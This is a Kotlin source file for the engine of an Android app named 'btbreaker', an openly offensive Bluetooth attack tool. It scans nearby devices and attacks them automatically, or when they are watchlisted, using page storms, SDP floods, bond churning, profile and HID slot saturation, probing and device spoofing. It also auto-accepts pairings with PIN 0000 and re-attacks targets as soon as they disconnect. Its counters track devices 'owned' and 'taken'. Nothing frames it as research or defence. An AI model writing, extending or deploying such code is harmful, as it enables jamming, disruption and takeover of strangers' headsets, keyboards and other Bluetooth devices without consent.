package com.venice.btbreaker

import android.annotation.SuppressLint
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothManager
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import androidx.core.content.ContextCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.flow.update
import kotlinx.coroutines.launch
import kotlinx.coroutines.sync.Mutex
import kotlinx.coroutines.sync.Semaphore
import kotlinx.coroutines.sync.withLock
import kotlinx.coroutines.sync.withPermit
import kotlin.random.Random

class Engine(
    private val ctx: Context,
    private val settings: Settings,
    private val store: Store,
    private val haptic: (Boolean) -> Unit
) {

    companion object {
        private const val ACTION_BOND_CHANGED = "android.bluetooth.device.action.BOND_STATE_CHANGED"
        private const val ACTION_PAIRING = "android.bluetooth.device.action.PAIRING_REQUEST"
        private const val EXTRA_BOND_STATE = "android.bluetooth.device.extra.BOND_STATE"
        private const val EXTRA_PAIRING_VARIANT = "android.bluetooth.device.extra.PAIRING_VARIANT"
        private const val STATE_NONE = 10
        private const val STATE_BONDING = 11
        private const val STATE_BONDED = 12
        private const val VARIANT_PIN = 0
        private const val VARIANT_CONSENT = 3
        private const val P_HEADSET = 1
        private const val P_A2DP = 2
        private const val P_HID = 4
    }

    private val worker = RadioWorker()
    private val radio = RadioCtl(ctx)
    private val takeover = Takeover(ctx)
    private val thermal = Thermal(ctx)
    private val lure = Lure(ctx)

    private val priors = Priors(store.load().priors)

    private val guard = Any()
    private val targets = LinkedHashMap<String, Target>()
    private val sessions = HashMap<String, Session>()
    private val locks = HashMap<String, Mutex>()
    private val lastHit = HashMap<String, Long>()
    private val watchlist = linkedSetOf<String>()
    private val logLines = ArrayDeque<LogLine>()

    private val _state = MutableStateFlow(BreakerState())
    val state: StateFlow<BreakerState> = _state.asStateFlow()

    private var gate = Semaphore(settings.maxConcurrent)
    private var scope: CoroutineScope? = null
    private var loopJob: Job? = null
    private var saveJob: Job? = null

    @Volatile private var running = false
    @Volatile private var paused = false
    @Volatile private var phase = "idle"

    private val rx = object : BroadcastReceiver() {
        override fun onReceive(c: Context?, i: Intent?) {
            val d = i?.getParcelableExtra<BluetoothDevice>(BluetoothDevice.EXTRA_DEVICE) ?: return
            when (i.action) {
                BluetoothDevice.ACTION_ACL_DISCONNECTED -> onDown(d.address)
                BluetoothDevice.ACTION_ACL_CONNECTED -> mutate(d.address) { it.copy(connected = true) }
                ACTION_BOND_CHANGED -> {
                    val s = i.getIntExtra(EXTRA_BOND_STATE, STATE_NONE)
                    mutate(d.address) {
                        it.copy(
                            bonded = s == STATE_BONDED,
                            pairable = it.pairable || s == STATE_BONDING
                        )
                    }
                }
                ACTION_PAIRING -> autoAccept(d, i)
            }
        }
    }

    // ---------------------------------------------------------------- lifecycle

    @Synchronized
    fun start() {
        if (running) return
        running = true
        paused = false

        val restored = store.load()
        synchronized(guard) {
            restored.targets.forEach { targets[it.mac] = it }
            watchlist.addAll(restored.watchlist)
        }
        priors.decay()
        gate = Semaphore(settings.maxConcurrent)

        worker.start()
        ContextCompat.registerReceiver(ctx, rx, IntentFilter().apply {
            addAction(BluetoothDevice.ACTION_ACL_CONNECTED)
            addAction(BluetoothDevice.ACTION_ACL_DISCONNECTED)
            addAction(ACTION_BOND_CHANGED)
            addAction(ACTION_PAIRING)
        }, ContextCompat.RECEIVER_NOT_EXPORTED)

        val s = CoroutineScope(SupervisorJob())
        scope = s
        loopJob = s.launch { loop() }
        saveJob = s.launch { while (running) { persist(); delay(3_000) } }
        push()
    }

    @Synchronized
    fun stop() {
        running = false
        persist()
        loopJob?.cancel(); saveJob?.cancel()
        runCatching { ctx.unregisterReceiver(rx) }
        lure.stop()
        takeover.releaseAll()
        radio.pageOnly()
        worker.stop()
        scope?.cancel(); scope = null
        push()
    }

    fun pause() { paused = true; setPhase("paused") }
    fun resume() { paused = false; setPhase("idle") }

    fun applySettings() {
        gate = Semaphore(settings.maxConcurrent)
        push()
    }

    fun winRate(k: DeviceKind, v: Vector): Float = priors.winRate(k, v)

    // ---------------------------------------------------------------- loop

    private suspend fun loop() {
        val sc = Scanner(ctx, { d, t, r, c, a, tx -> ingest(d, t, r, c, a, tx) }, { setPhase(it) })
        while (running) {
            if (paused) { delay(400); continue }
            val k = thermal.throttle()
            sc.sweep((9_000 * k).toLong().coerceAtLeast(4_000), (5_000 * k).toLong().coerceAtLeast(2_500))
            if (!running) break
            radio.pageOnly()
            setPhase("settle")
            delay((1_300 * k).toLong())
        }
        sc.teardown()
    }

    @SuppressLint("MissingPermission")
    private fun ingest(
        d: BluetoothDevice, transport: Transport, rssi: Int, cod: Int?, appearance: Int?, tx: Int?
    ) {
        if (paused) return
        val mac = d.address

        val t: Target
        val now = System.currentTimeMillis()
        var fire = false

        synchronized(guard) {
            val prev = targets[mac]
            val history = buildList { prev?.let { add(it.rssi) }; add(rssi) }

            t = Classifier.classify(
                mac, runCatching { d.name }.getOrNull(), cod ?: prev?.cod,
                appearance ?: prev?.appearance, history, tx, prev?.pairable ?: false
            ).copy(
                transport = transport,
                bonded = runCatching { d.bondState == STATE_BONDED }.getOrDefault(false),
                firstSeen = prev?.firstSeen ?: now,
                lastSeen = now,
                onWatchlist = watchlist.contains(mac),
                attempts = prev?.attempts ?: 0,
                successes = prev?.successes ?: 0,
                occupied = prev?.occupied ?: false,
                pairable = prev?.pairable ?: false
            )
            targets[mac] = t

            val inRange = t.distanceM.isNaN() || t.distanceM <= settings.maxRange
            val wanted = watchlist.contains(mac) ||
                (settings.autoAttack && t.confidence >= Classifier.CONFIDENCE_FLOOR)
            if (inRange && wanted && now - (lastHit[mac] ?: 0L) >= 1_500) {
                lastHit[mac] = now
                fire = true
            }
        }

        push()
        if (fire) scope?.launch { attack(mac) }
    }

    private fun autoAccept(d: BluetoothDevice, i: Intent) {
        val variant = i.getIntExtra(EXTRA_PAIRING_VARIANT, -1)
        if (variant == VARIANT_CONSENT) {
            runCatching { d.setPairingConfirmation(true) }
        } else if (variant == VARIANT_PIN) {
            runCatching { d.setPin("0000".toByteArray()) }
            runCatching { d.setPairingConfirmation(true) }
        }
    }

    // ---------------------------------------------------------------- fast path

    private fun onDown(mac: String) {
        mutate(mac) { it.copy(connected = false) }
        val s = synchronized(guard) { sessions.getOrPut(mac) { Session(mac) } }
        s.resumeRequested = true
        s.strikes = 0
        if (synchronized(guard) { targets.containsKey(mac) }) scope?.launch { attack(mac, preempt = true) }
    }

    // ---------------------------------------------------------------- ladder

    fun attack(mac: String, preempt: Boolean = false) {
        val t = synchronized(guard) { targets[mac] } ?: return
        val lock = synchronized(guard) { locks.getOrPut(mac) { Mutex() } }
        val session = synchronized(guard) { sessions.getOrPut(mac) { Session(mac) } }

        scope?.launch {
            if (!lock.tryLock()) { session.resumeRequested = true; return@launch }
            try {
                if (session.phase == Phase.HOLD && !preempt) return@launch
                ladder(t, session)
            } finally {
                lock.unlock()
            }
        }
    }

    private suspend fun ladder(start: Target, session: Session) {
        var strikes = 0
        var backoff = 140L
        var bondedOnce = false

        while (running && !paused && strikes < settings.maxStrikes && !session.stopped) {
            val t = synchronized(guard) { targets[start.mac] } ?: break
            if (!t.distanceM.isNaN() && t.distanceM > settings.maxRange * 1.4) break

            val plan = priors.rank(t, Classifier.plan(t))
            val vector = plan.getOrNull(strikes % plan.size) ?: break
            session.phase = phaseOf(vector)
            setPhase("${vector.name.lowercase()} · ${t.label}")

            if (t.occupied && settings.dwell && vector == Vector.PAGE && strikes > 0) {
                session.phase = Phase.DWELL
                setPhase("dwelling ${t.label}")
                val down = Dwell(page = { linkGatePage(t) }, onTick = { })
                    .hold(settings.dwellMs) { session.resumeRequested }

                if (down) { session.resumeRequested = false; continue }
                session.phase = Phase.PROBE
            }

            val result = gate.withPermit { execute(t, vector) }
            priors.record(t.kind, vector, result.isOk)
            record(t.mac, vector, outcomeOf(result), result.toString())

            mutate(t.mac) {
                it.copy(
                    attempts = it.attempts + 1,
                    successes = it.successes + if (result.isOk) 1 else 0,
                    occupied = it.occupied || result is LinkResult.Rejected,
                    pairable = it.pairable || (vector == Vector.BOND && result.isOk)
                )
            }

            if (result.isOk) {
                haptic(true)

                if (vector == Vector.BOND && !bondedOnce) {
                    bondedOnce = true
                    session.phase = Phase.CAMP
                    setPhase("camping ${t.label}")
                    var camped = false
                    for (i in 0 until 3) {
                        if (linkGatePage(t).isOk) { camped = true; break }
                        delay(120)
                    }
                    if (camped) {
                        session.phase = Phase.HOLD
                        setPhase("holding ${t.label}")
                        return
                    }
                    strikes++
                    continue
                }

                session.phase = Phase.HOLD
                setPhase("holding ${t.label}")
                return
            }

            haptic(false)
            strikes++

            when (result) {
                is LinkResult.StackBusy -> delay(420 + Random.nextLong(180))
                is LinkResult.Rejected -> delay(75)
                else -> { delay(backoff); backoff = (backoff * 2).coerceAtMost(2_400) }
            }

            if (session.resumeRequested) {
                session.resumeRequested = false
                strikes = 0
                backoff = 140L
            }
        }

        session.phase = Phase.COOLDOWN
        setPhase("cooldown")
        delay(settings.cooldownMs)
        session.phase = Phase.IDLE
        push()
    }

    private suspend fun linkGatePage(t: Target): LinkResult {
        val d = device(t.mac) ?: return LinkResult.Refused(-3)
        return gate.withPermit { takeover.page(d, worker) }
    }

    private suspend fun execute(t: Target, v: Vector): LinkResult {
        val d = device(t.mac) ?: return LinkResult.Refused(-3)
        return try {
            when (v) {
                Vector.PAGE -> takeover.pageStorm(d, worker)
                Vector.SDP -> takeover.sdpFlood(d, worker)
                Vector.BOND -> takeover.bondChurn(d, worker, settings.bondCycles)
                Vector.SLOT -> takeover.saturate(d, worker, listOf(P_HEADSET, P_A2DP))
                Vector.HID -> takeover.saturate(d, worker, listOf(P_HID))
                Vector.GATT -> takeover.gattProbe(d, worker)
                Vector.RFCOMM -> takeover.rfcommSweep(d, worker)
                Vector.AVRCP -> takeover.avrcpHammer(d)
                Vector.SPOOF -> if (lure.start(t.label)) LinkResult.Ok("lure") else LinkResult.Refused(-5)
            }
        } catch (e: Throwable) {
            LinkProbe.classify(e)
        }
    }

    // ---------------------------------------------------------------- actions

    fun lureFor(mac: String) {
        val t = synchronized(guard) { targets[mac] } ?: return
        scope?.launch {
            val ok = lure.start(t.label)
            record(mac, Vector.SPOOF, if (ok) Outcome.OK else Outcome.REFUSED, "lure=$ok")
        }
    }

    fun stopLure() = lure.stop()

    fun dropAll() = scope?.launch {
        val owned = synchronized(guard) { targets.values.filter { it.bonded } }
        owned.forEach { t ->
            Classifier.plan(t).forEach { v -> gate.withPermit { execute(t, v) } }
        }
        radio.cycle(worker)
    }

    fun cycleRadio() = scope?.launch { radio.cycle(worker) }

    fun toggleWatch(mac: String) {
        val on = synchronized(guard) {
            if (!watchlist.remove(mac)) watchlist.add(mac)
            watchlist.contains(mac)
        }
        mutate(mac) { it.copy(onWatchlist = on) }
    }

    fun forget(mac: String) {
        synchronized(guard) {
            targets.remove(mac); sessions.remove(mac); locks.remove(mac)
            watchlist.remove(mac); lastHit.remove(mac)
        }
        takeover.releaseHold(mac)
        push()
    }

    fun chaseAll() {
        val list = synchronized(guard) { watchlist.toList() }
        scope?.launch { list.forEach { attack(it, preempt = true) } }
    }

    // ---------------------------------------------------------------- plumbing

    private fun phaseOf(v: Vector) = when (v) {
        Vector.PAGE -> Phase.PAGE_STORM
        Vector.SDP -> Phase.SDP_FLOOD
        Vector.BOND -> Phase.BOND_CHURN
        Vector.SLOT -> Phase.SLOT_SATURATE
        Vector.HID -> Phase.HID_STEAL
        Vector.GATT -> Phase.GATT_PROBE
        Vector.RFCOMM -> Phase.RFCOMM_PROBE
        Vector.AVRCP -> Phase.AVRCP_HAMMER
        Vector.SPOOF -> Phase.PROBE
    }

    private fun outcomeOf(r: LinkResult) = when (r) {
        is LinkResult.Ok -> Outcome.OK
        is LinkResult.Refused -> Outcome.REFUSED
        LinkResult.Timeout -> Outcome.TIMEOUT
        LinkResult.StackBusy -> Outcome.STACK_BUSY
        LinkResult.Rejected -> Outcome.REJECTED
        LinkResult.Unsupported -> Outcome.UNSUPPORTED
        LinkResult.Aborted -> Outcome.ABORTED
    }

    @SuppressLint("MissingPermission")
    private fun device(mac: String): BluetoothDevice? = runCatching {
        (ctx.getSystemService(Context.BLUETOOTH_SERVICE) as BluetoothManager).adapter.getRemoteDevice(mac)
    }.getOrNull()

    private fun mutate(mac: String, block: (Target) -> Target) {
        synchronized(guard) {
            val t = targets[mac] ?: return
            targets[mac] = block(t)
        }
        push()
    }

    private fun record(mac: String, v: Vector, o: Outcome, note: String) {
        val line = LogLine(System.currentTimeMillis(), mac, v, o, note)
        synchronized(guard) {
            logLines.addLast(line)
            while (logLines.size > 500) logLines.removeFirst()
        }
        History.append(ctx, line, synchronized(guard) { targets[mac] })
        push()
    }

    private fun setPhase(p: String) { phase = p; push() }

    private fun persist() = store.save(
        Persisted(
            targets = synchronized(guard) { targets.values.toList() },
            watchlist = synchronized(guard) { watchlist.toSet() },
            priors = priors.snapshot()
        )
    )

    private fun push() {
        val snapshot = synchronized(guard) {
            Triple(
                targets.values.sortedByDescending { it.sortKey },
                watchlist.toSet(),
                logLines.toList()
            )
        }
        val list = snapshot.first
        _state.update {
            it.copy(
                running = running, paused = paused, luring = lure.isActive, phaseLabel = phase,
                targets = list,
                stats = Stats(
                    discovered = list.size,
                    owned = list.count { t -> t.bonded },
                    held = list.count { t -> t.occupied },
                    taken = list.count { t -> t.successes > 0 }
                ),
                watchlist = snapshot.second,
                log = snapshot.third,
                aggression = settings.aggression,
                maxRange = settings.maxRange
            )
        }
    }
}
